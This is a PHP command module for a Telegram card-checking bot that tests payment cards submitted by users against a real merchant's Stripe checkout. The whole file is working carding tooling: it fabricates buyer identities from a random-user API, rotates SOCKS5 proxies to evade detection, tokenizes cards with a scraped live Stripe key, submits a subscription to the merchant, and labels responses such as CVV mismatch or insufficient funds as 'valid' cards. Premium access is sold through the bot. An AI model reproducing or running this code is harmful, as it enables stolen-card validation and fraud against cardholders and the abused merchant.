<?php
$message = $message ?? '';


if(cmd($message, "mbt")){

    is_registerv();
$NameGater ='Morbiut';
$gateway = "/mbt $NameGater";
is_gateroff($NameGater); //off Gater
is_freeuser(); // true ´Premium
deleteprm($userId); // delete Premium
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
                'disable_web_page_preview' => true,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Security System ⚠️
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Pasarela: <code>Stripe Auth</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Format: <code>!mbt card|month|year|cvv</code>
━━━━━━━━━━━━━━━━</b>"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"];
$mes = $card["MES"];
$ano = $card["ANO"];
$cvv = $card["CVV"];
$valid = $card["valid"];


if($valid == "ERROR"){
reply_to($chatId,$message_id,$keyboard,"<b>Invalid format</b>");
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply_to($chatId,$message_id,$keyboard,"<b>Bin Banned</b>.");
exit();
}

$userRankInfo = getUserRankAndInfo($userId, $username);
$Rank = $userRankInfo['rank'];
$displayUsername = $userRankInfo['username'];

is_Antispma($userId, $chatId, $messageId, $keyboard);
    
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '🏳️';

if($scheme == 'PREPAID'){
reply_to($chatId,$message_id,$keyboard,"<b>Bin PREPAID Banned</b>.");
die();
}

$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
    'disable_web_page_preview' => true,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>WAIT A FEW SECONDS 🟥</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>Processing...</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>
"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

$colorSteps = ['🟥', '🟧', '🟨', '🟦', '🟪'];
$stepTexts = ['INITIALIZING...', 'CONNECTING...', 'PROCESSING...', 'VALIDATING...', 'FINALIZING...'];

for ($progressStep = 0; $progressStep < 3; $progressStep++) {
    $currentColor = $colorSteps[$progressStep % count($colorSteps)];
    $currentText = $stepTexts[$progressStep % count($stepTexts)];
    $elapsed = ($progressStep + 1) * 2;
    
    bot('editMessageText', [
        'chat_id' => $chatId,
        'message_id' => $messageidtoedit,
        'disable_web_page_preview' => true,
        'parse_mode' => 'HTML',
        'text' => "<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ \$- Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$currentText $currentColor</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>{$elapsed}s</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
    ]);
    usleep(800000);
}

antisppre($userId); //Premium
antispFree($userId); //Free User

# ------------ Ramdom User ------------ #

$rotate = rotate();
$socks5 = socks5();


$guid = GUID();
$muid = GUID();
$sid = GUID();

$json = file_get_contents("https://randomuser.me/api/?nat=us");
$data = json_decode($json, true);
$user = $data["results"][0];
$providers = array('gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com');
$provider = $providers[array_rand($providers)];
$email = strtolower($user["name"]["first"]) . '' . strtolower($user["name"]["last"]) . '@' . $provider;
$firstname = $user["name"]["first"];
$lastname = $user["name"]["last"];
$street = $user["location"]["street"]["name"] . ' ' . $user["location"]["street"]["number"];
$state = $user["location"]["state"];
$city = $user["location"]["city"];
$phone = $user["phone"];
$zip = $user["location"]["postcode"];

$password = substr(str_shuffle('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'), 0, 12);

$stateAb = [
    "Alabama" => "AL",
    "Alaska" => "AK",
    "Arizona" => "AZ",
    "Arkansas" => "AR",
    "California" => "CA",
    "Colorado" => "CO",
    "Connecticut" => "CT",
    "Delaware" => "DE",
    "District of Columbia" => "DC",
    "Florida" => "FL",
    "Georgia" => "GA",
    "Hawaii" => "HI",
    "Idaho" => "ID",
    "Illinois" => "IL",
    "Indiana" => "IN",
    "Iowa" => "IA",
    "Kansas" => "KS",
    "Kentucky" => "KY",
    "Louisiana" => "LA",
    "Maine" => "ME",
    "Maryland" => "MD",
    "Massachusetts" => "MA",
    "Michigan" => "MI",
    "Minnesota" => "MN",
    "Mississippi" => "MS",
    "Missouri" => "MO",
    "Montana" => "MT",
    "Nebraska" => "NE",
    "Nevada" => "NV",
    "New Hampshire" => "NH",
    "New Jersey" => "NJ",
    "New Mexico" => "NM",
    "New York" => "NY",
    "North Carolina" => "NC",
    "North Dakota" => "ND",
    "Ohio" => "OH",
    "Oklahoma" => "OK",
    "Oregon" => "OR",
    "Pennsylvania" => "PA",
    "Rhode Island" => "RI",
    "South Carolina" => "SC",
    "South Dakota" => "SD",
    "Tennessee" => "TN",
    "Texas" => "TX",
    "Utah" => "UT",
    "Vermont" => "VT",
    "Virginia" => "VA",
    "Washington" => "WA",
    "West Virginia" => "WV",
    "Wisconsin" => "WI",
    "Wyoming" => "WY",
];
$regioncode = $stateAb["$state"];


$cookies = tempnam(sys_get_temp_dir(), 'cookie');


$user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPad; CPU iPadOS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/605.1.15",
  ];
  
$ua = $user_agents[array_rand($user_agents)];


$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://dashboard.odeum.io/api/2.0/subscriptions/check_new_subscriber.json');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'authority: dashboard.odeum.io';
$headers[] = 'accept: application/json, text/plain, */*';
$headers[] = 'accept-language: es-ES,es;q=0.9';
$headers[] = 'content-type: application/json';
$headers[] = 'origin: https://www.promusiclessons.tv';
$headers[] = 'referer: https://www.promusiclessons.tv/';
$headers[] = 'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36';
$headers[] = 'x-account-property: Promltvakseiwoaeh208913901273';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"email":"'.$email.'","subscription_plan_id":628}');
$curl = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.stripe.com/v1/tokens');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'authority: api.stripe.com';
$headers[] = 'accept: application/json';
$headers[] = 'accept-language: es-ES,es;q=0.9';
$headers[] = 'content-type: application/x-www-form-urlencoded';
$headers[] = 'origin: https://js.stripe.com';
$headers[] = 'referer: https://js.stripe.com/';
$headers[] = 'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'card[name]='.$firstname.'+'.$lastname.'&card[number]='.$cc.'&card[cvc]='.$cvv.'&card[exp_month]='.$mes.'&card[exp_year]='.$ano.'&card[address_zip]='.$zip.'&guid='.$guid.'&muid='.$muid.'&sid='.$sid.'&payment_user_agent=stripe.js%2F97f7346823%3B+stripe-js-v3%2F97f7346823%3B+card-element&referrer=https%3A%2F%2Fwww.promusiclessons.tv&time_on_page=1980823&key=pk_live_T9751xpvoCPk1TxnbUxaTAoN&pasted_fields=number');
$curl = curl_exec($ch);
$token_id = trim(getStr($curl, '"id": "', '"'));

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://dashboard.odeum.io/api/2.0/subscriptions/subscribe_through_web.json');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'authority: dashboard.odeum.io';
$headers[] = 'accept: application/json, text/plain, */*';
$headers[] = 'accept-language: es-ES,es;q=0.9';
$headers[] = 'content-type: application/json';
$headers[] = 'origin: https://www.promusiclessons.tv';
$headers[] = 'referer: https://www.promusiclessons.tv/';
$headers[] = 'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36';
$headers[] = 'x-account-property: Promltvakseiwoaeh208913901273';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"subscription_plan_id":628,"has_coupon":false,"coupon_code":"","email":"'.$email.'","name":"'.$firstname.' '.$lastname.'","cc_valid":true,"allow_coupon":true,"subscription_eligible":true,"stripe_source_token":"'.$token_id.'","planData":{"id":628,"account_id":1351,"stripe_id":"Production-1351-628","apple_product_id":"promusic_monthly","roku_product_id":"promusic_monthly","google_product_id":"promusic_monthly","name":"Monthly ProMusic","statement_descriptor":"ProMusicLessons.tv","interval":"month","interval_count":1,"amount":499,"display_price":"$4.99/Mo","trial_period_days":7,"status":"Live","order":0,"created":"2023-02-16 09:15:45","modified":"2023-04-01 17:14:34","discount":null,"months_in_plan":1,"yearly_normalized_amount":499,"label":"$4.99/Mo (7 Day Free Trial)"}}');
$result2 = curl_exec($ch);
$message = trim(getStr($result2, '"message":"', '"'));

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$timet = substr($tiempo, 0, 4);
bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>PROCESSING... 🟦</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);

if($message == 'success":true' || strpos($result2, 'success":true') !== false){ 
$status = "Approved! 🟩";
$response = "Approved!";
}elseif($message == "Your card's security code is incorrect." || strpos($result2, 'incorrect_cvc') !== false){
$status = "Approved! 🟩";
$response = "CVV Mismatch - Card Valid";
}elseif (strpos($result2, "Insufficient funds") !== false || strpos($result2, 'insufficient_funds') !== false){ 
$status = "Approved! 🟩";
$response = "Insufficient Funds - Card Valid";
}elseif (strpos($result2, "3D secure failed") !== false || strpos($result2, 'authentication_required') !== false){ 
$status = "[ DECLINED ] ❌";
$response = "3D Secure Required";
}elseif (strpos($result2, 'do_not_honor') !== false){
$status = "[ DECLINED ] ❌";
$response = "Do Not Honor";
}elseif (strpos($result2, 'card_declined') !== false){
$status = "[ DECLINED ] ❌";
$response = "Card Declined";
}elseif (strpos($result2, 'expired_card') !== false){
$status = "[ DECLINED ] ❌";
$response = "Expired Card";
}elseif (strpos($result2, 'generic_decline') !== false){
$status = "[ DECLINED ] ❌";
$response = "Generic Decline";
}else{
$status = "[ DECLINED ] ❌";
$response = !empty($message) && $message != "null" ? $message : "Unknown Error";
}
bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$status</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>$response</code>
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card Check info: Proxy's: <code>Live ✅</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>$tiempo</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=>$message_id,
            'parse_mode'=>'HTML',
            'reply_markup'=> json_encode(['inline_keyboard'=>[
                [['text'=>'Buy a premium membership here!','url'=>getOwnerContactUrl()]]
                ],'resize_keyboard'=>true])
            ]);  


}


?>